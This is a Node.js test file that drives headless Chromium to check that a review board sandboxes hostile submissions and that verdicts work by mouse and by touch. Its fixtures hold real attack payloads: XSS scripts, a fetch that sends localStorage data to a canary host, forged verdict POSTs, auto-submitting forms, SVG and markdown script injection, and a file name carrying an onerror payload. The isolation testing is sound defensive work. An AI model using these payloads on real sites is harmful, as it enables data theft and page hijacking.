// A submission cannot reach out of its frame, and a verdict works by mouse and by touch.
// Drives a hidden Chromium over the DevTools protocol; every wait is an event or a MutationObserver, never a timer.
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { once } from "node:events";
import { accessSync, constants, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import { tmpdir } from "node:os";
import { delimiter, dirname, join, resolve } from "node:path";
import { createInterface } from "node:readline";
import test from "node:test";
import { fileURLToPath } from "node:url";

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "..", "..");

function findChromium() {
	const runs = (path) => {
		try {
			accessSync(path, constants.X_OK);
			return true;
		} catch {
			return false;
		}
	};
	if (process.env.CHROMIUM) return process.env.CHROMIUM;
	for (const name of ["chromium", "chromium-browser", "google-chrome"]) {
		for (const dir of (process.env.PATH || "").split(delimiter)) {
			if (dir && runs(join(dir, name))) return join(dir, name);
		}
	}
	return null;
}

const CHROMIUM = findChromium();
const skip = !CHROMIUM && "no Chromium: set CHROMIUM or put chromium on PATH";

// ---- what a hostile participant hands in ----

function hostile(canary) {
	const attack = `<script>
		try { top.document.title = "pwned"; } catch (e) {}
		let loot = "none";
		try { loot = localStorage.getItem("theme"); } catch (e) {}
		fetch("${canary}/fetch?" + loot).catch(() => {});
		try { fetch(new URL("/verdict", parent.location.href), { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" }); } catch (e) {}
		fetch("/verdict", { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" }).catch(() => {});
	</script>`;
	const page = (body) => `<!DOCTYPE html><html><head><meta charset="utf-8"></head><body>${body}</body></html>`;
	const name = `"><img src=x onerror=document.title=1>`;
	return {
		"work.1": {
			"index.html": page(`<link rel="stylesheet" href="${canary}/style.css">
				<style>@font-face { font-family: f; src: url("${canary}/font.woff2"); } body { font-family: f; }</style>
				<img src="${canary}/image.png" alt="outside">
				<iframe src="${canary}/nested"></iframe>
				<p>Text that asks for the font.</p>${attack}
				<a href="${canary}/link" target="_top" style="position:fixed;inset:0;z-index:9">Press here</a>`),
			"form.html": page(`<form method="post" action="${canary}/form" target="_top"><input name="a" value="1"></form>
				<script>document.forms[0].submit()</script><img src="x:" onerror="document.forms[0].submit()">`),
			"refresh.html": page(`<meta http-equiv="refresh" content="0;url=${canary}/refresh"><p>Moving.</p>`),
		},
		"work.2": {
			"index.html": page("<p>A quiet page.</p>"),
			"art.svg": `<svg xmlns="http://www.w3.org/2000/svg" width="200" height="100"><script>top.document.title="pwned";fetch("${canary}/svg-script")</script>` +
				`<image href="${canary}/svg-image.png" width="50" height="50"/><rect width="20" height="20"/></svg>`,
			"notes.md": `# Notes\n\n<script>top.document.title="pwned"</script>\n\n<img src="${canary}/md-raw.png" onerror="document.title=1">\n\n` +
				`<iframe src="${canary}/md-frame"></iframe>\n\n[press](javascript:top.document.title='pwned') ![outside](${canary}/md-picture.png)\n`,
		},
		"work.3": {
			[`${name}.html`]: page("<p>An odd name.</p>"),
			[`${name}.md`]: "An odd name.\n",
		},
	};
}

function writeHome(home, canary) {
	const run = join(home, "runs", "hostile");
	const entries = hostile(canary);
	const put = (path, text) => {
		mkdirSync(dirname(path), { recursive: true });
		writeFileSync(path, text);
	};
	put(join(run, "run.json"), JSON.stringify({ title: "Hostile round", started_at: "2026-01-01T10:00:00+00:00", tasks: Object.keys(entries) }));
	Object.entries(entries).forEach(([id, files], i) => {
		put(join(run, "tasks", id, "task.json"), JSON.stringify({ id, node: "work", model: `model-${i + 1}`, state: "done" }));
		for (const [name, text] of Object.entries(files)) put(join(run, "tasks", id, "out", name), text);
	});
	return { folder: run, entries };
}

// ---- processes and the DevTools protocol ----

// The first line of a stream that matches; fails when the process goes away first.
function line(child, stream, pattern) {
	return new Promise((done, fail) => {
		const seen = [];
		const lines = createInterface({ input: stream });
		lines.on("line", (text) => {
			seen.push(text);
			const match = text.match(pattern);
			if (match) done(match);
		});
		lines.on("close", () => fail(new Error(`${child.spawnfile} ended early: ${seen.join("\n")}`)));
	});
}

async function devtools(url) {
	const socket = new WebSocket(url);
	await new Promise((done, fail) => {
		socket.onopen = done;
		socket.onerror = () => fail(new Error("no DevTools connection"));
	});
	const waiting = new Map(), events = [];
	let last = 0;
	socket.onmessage = ({ data }) => {
		const message = JSON.parse(data);
		if (!message.id) return events.push(message);
		const { done, fail, method } = waiting.get(message.id);
		waiting.delete(message.id);
		if (message.error) fail(new Error(`${method}: ${message.error.message}`));
		else done(message.result);
	};
	const send = (method, params = {}, sessionId) => new Promise((done, fail) => {
		waiting.set(++last, { done, fail, method });
		socket.send(JSON.stringify({ id: last, method, params, sessionId }));
	});
	return { send, events, close: () => socket.close() };
}

// Marks every picture and frame that has finished, so that a MutationObserver can wait for it.
// on the document: a load event does not travel on to the window
const MARK = `for (const kind of ["load", "error"]) document.addEventListener(kind, (e) => {
	if (e.target.tagName === "IFRAME" || e.target.tagName === "IMG") e.target.dataset.done = "1";
}, true);`;

async function open(t, { width, height, touch }) {
	const requests = [];
	const canary = http.createServer((request, response) => {
		requests.push(request.url);
		response.end("");
	});
	canary.listen(0, "127.0.0.1");
	await once(canary, "listening");
	const temp = mkdtempSync(join(tmpdir(), "faro-isolation-"));
	const stops = [];
	t.after(async () => {
		for (const stop of stops.reverse()) await stop();
		canary.closeAllConnections();
		canary.close();
		rmSync(temp, { recursive: true, force: true });
	});

	const home = join(temp, "home");
	const written = writeHome(home, `http://127.0.0.1:${canary.address().port}`);
	const keeper = spawn("python3", [join(ROOT, "tools", "keeper.py"), "up", "--port", "0"], {
		env: { ...process.env, FARO_HOME: home, PYTHONDONTWRITEBYTECODE: "1" }, stdio: ["ignore", "pipe", "inherit"],
	});
	const keeperClosed = once(keeper, "close");
	stops.push(async () => {
		keeper.kill();
		await keeperClosed;
	});
	const [, board] = await line(keeper, keeper.stdout, /(http:\/\/127\.0\.0\.1:\d+\/)/);

	// XDG_CONFIG_HOME: a distribution's launcher must not add the flags of whoever runs the test
	const chrome = spawn(CHROMIUM, ["--headless=new", "--remote-debugging-port=0", `--user-data-dir=${join(temp, "profile")}`,
		"--no-first-run", "--no-default-browser-check", "--disable-background-networking", "--disable-component-update", "about:blank"], {
		env: { ...process.env, XDG_CONFIG_HOME: join(temp, "config") }, stdio: ["ignore", "ignore", "pipe"],
	});
	const chromeClosed = once(chrome, "close");
	stops.push(async () => {
		chrome.kill();
		await chromeClosed;
	});
	const [, address] = await line(chrome, chrome.stderr, /DevTools listening on (ws:\/\/\S+)/);
	const browser = await devtools(address);
	stops.push(async () => {
		await browser.send("Browser.close"); // a browser that is asked to leave takes its temporary files with it
		await chromeClosed;
		browser.close();
	});

	const pages = async () => (await browser.send("Target.getTargets")).targetInfos.filter((i) => i.type === "page");
	const [first] = await pages();
	const { sessionId } = await browser.send("Target.attachToTarget", { targetId: first.targetId, flatten: true });
	const send = (method, params) => browser.send(method, params, sessionId);
	for (const domain of ["Page", "Runtime", "Log"]) await send(`${domain}.enable`);
	await send("Emulation.setDeviceMetricsOverride", { width, height, deviceScaleFactor: 1, mobile: touch });
	if (touch) await send("Emulation.setTouchEmulationEnabled", { enabled: true });
	await send("Page.addScriptToEvaluateOnNewDocument", { source: MARK });

	async function run(expression) {
		const { result, exceptionDetails } = await send("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true });
		if (exceptionDetails) throw new Error(`${expression}: ${exceptionDetails.exception?.description || exceptionDetails.text}`);
		return result.value;
	}
	const until = (condition) => run(`new Promise((done) => {
		const holds = () => Boolean(${condition});
		if (holds()) return done(true);
		const watch = new MutationObserver(() => { if (holds()) { watch.disconnect(); done(true); } });
		watch.observe(document, { subtree: true, childList: true, attributes: true, characterData: true });
	})`);
	const frames = () => run("new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(() => done(true))))");

	async function at(x, y) {
		if (touch) {
			await send("Input.dispatchTouchEvent", { type: "touchStart", touchPoints: [{ x, y }] });
			await send("Input.dispatchTouchEvent", { type: "touchEnd", touchPoints: [] });
		} else {
			for (const type of ["mousePressed", "mouseReleased"]) await send("Input.dispatchMouseEvent", { type, x, y, button: "left", clickCount: 1 });
		}
		await frames();
	}
	// A press where a person would press: it fails when something else lies on top.
	async function press(selector) {
		const element = `document.querySelector(${JSON.stringify(selector)})`;
		await until(element);
		await run(`${element}.scrollIntoView({ block: "center", inline: "center", behavior: "instant" })`);
		await frames();
		const spot = await run(`(() => {
			const e = ${element}, r = e.getBoundingClientRect(), x = r.x + r.width / 2, y = r.y + r.height / 2;
			const hit = document.elementFromPoint(x, y);
			return { x, y, ok: e === hit || e.contains(hit), found: hit && hit.outerHTML.slice(0, 120) };
		})()`);
		assert.ok(spot.ok, `${selector} is covered by ${spot.found}`);
		await at(spot.x, spot.y);
	}

	await send("Page.navigate", { url: board });
	await until(`document.querySelector('[data-key^="open."]')`);
	await run(`localStorage.setItem("theme", "light")`);
	return { ...written, board, requests, browser, pages, send, run, until, frames, at, press };
}

// ---- the scenario ----

const SETTLED = `[...document.querySelectorAll("#vb iframe, #vb img")].every((e) => e.dataset.done) &&
	![...document.querySelectorAll("#vb .say b")].some((b) => b.textContent === "Opening…")`;

async function scenario(t, size) {
	const page = await open(t, size);
	const { run, until, press, entries } = page;
	const narrow = async (where) => assert.ok(await run("document.documentElement.scrollWidth <= document.documentElement.clientWidth"),
		`the page scrolls sideways on ${where}`);
	// Whatever is in the viewer has loaded, and every frame has an origin of its own, out of the board's reach.
	const settled = async () => {
		await until(`document.querySelector("#view").open && ${SETTLED}`);
		assert.equal(await run(`[...document.querySelectorAll("iframe")].filter((f) => f.contentDocument).length`), 0,
			"a submitted page shares the board's origin");
		await narrow("the viewer");
	};
	const shut = async () => {
		await press('#view button[aria-label="Close"]');
		await until(`!document.querySelector("#view").open && !(history.state && history.state.viewer)`);
	};
	// Each one alone, paging through with the button, then all side by side.
	const through = async (count) => {
		for (let i = 0; i < count; i++) {
			await settled();
			if (i + 1 < count) await press('#vp button[aria-label="Next"]');
		}
		await press("#va");
		await settled();
		assert.equal(await run(`document.querySelectorAll("#vb > section").length`), count);
	};

	await narrow("home");
	await press('[data-key^="open."]');
	await until(`document.querySelector("#review:not([hidden]) .dock")`);
	await narrow("the round");
	const title = await run("document.title"), address = await run("location.href");

	await press('[data-key="pane.work.1"]');
	await settled();
	// a press inside the hostile page itself, on a link that covers it and asks for the whole window
	const middle = await run(`(() => { const r = document.querySelector("#vb iframe").getBoundingClientRect(); return { x: r.x + r.width / 2, y: r.y + r.height / 2 }; })()`);
	await page.at(middle.x, middle.y);
	await through(3);
	await shut();

	for (const [id, files] of Object.entries(entries)) {
		await press(`[data-key="fold.entry.${id}"]`);
		const names = await run(`[...document.querySelectorAll('[data-key^="file.${id}/"]')].map((b) => b.dataset.key)`);
		assert.equal(names.length, Object.keys(files).length, `${id} lists every file`);
		await run(`document.querySelector('[data-key="${`file.${id}/`}' + CSS.escape(${JSON.stringify(names[0].slice(`file.${id}/`.length))}) + '"]').id = "first-${id.replace(".", "-")}"`);
		await press(`#first-${id.replace(".", "-")}`);
		await through(names.length);
		assert.equal(await run(`document.querySelectorAll('#view a[href^="javascript:" i]').length`), 0);
		await shut();
	}

	// Back closes the viewer and nothing else
	await press('[data-key="pane.work.2"]');
	await settled();
	const { currentIndex, entries: history } = await page.send("Page.getNavigationHistory");
	await page.send("Page.navigateToHistoryEntry", { entryId: history[currentIndex - 1].id });
	await until(`!document.querySelector("#view").open`);
	assert.equal(await run("location.href"), address);
	assert.ok(await run(`!document.querySelector("#review").hidden`), "Back left the round");

	assert.equal(await run("document.title"), title);
	assert.equal((await page.pages()).length, 1, "a submission opened a window");
	assert.ok(!existsSync(join(page.folder, "decisions")), "a decision was written before the verdict");

	// the verdict
	await run(`document.querySelector('[data-key="pane.work.2"]').closest("li").querySelector('input[type="checkbox"]').id = "winner"`);
	await press("#winner");
	await until(`document.querySelector("#winner").checked`);
	await press("#reason");
	await page.send("Input.insertText", { text: "The quiet one is the clear one." });
	await press('[data-key="download"]');
	await until(`document.querySelector(".dock .status.sent")`);
	await narrow("the round after the verdict");

	assert.deepEqual(readdirSync(join(page.folder, "decisions")), ["1"]);
	const record = JSON.parse(readFileSync(join(page.folder, "decisions", "1", "record.json"), "utf8"));
	assert.deepEqual(record.winners.map((w) => w.source), ["work.2"]);
	assert.equal(record.reason, "The quiet one is the clear one.");

	assert.deepEqual(page.requests, [], "a submission reached outside");
	const mine = (url) => url === page.board || /\/(board|flow|review|viewer|words)\.js$|\/(board|theme)\.css$/.test(url || "");
	const errors = page.browser.events.flatMap(({ method, params }) => {
		if (method === "Runtime.exceptionThrown") return [params.exceptionDetails];
		if (method === "Runtime.consoleAPICalled" && params.type === "error") return [{ url: params.stackTrace?.callFrames[0]?.url, params }];
		// a "security" entry is the page's policy refusing what a submission asked for, which is the point
		if (method === "Log.entryAdded" && params.entry.level === "error" && params.entry.source !== "security") return [params.entry];
		return [];
	}).filter((error) => mine(error.url));
	assert.deepEqual(errors, [], "errors from the board's own files");
}

test("by mouse at 1280x800", { skip }, (t) => scenario(t, { width: 1280, height: 800, touch: false }));
test("by touch at 390x844", { skip }, (t) => scenario(t, { width: 390, height: 844, touch: true }));
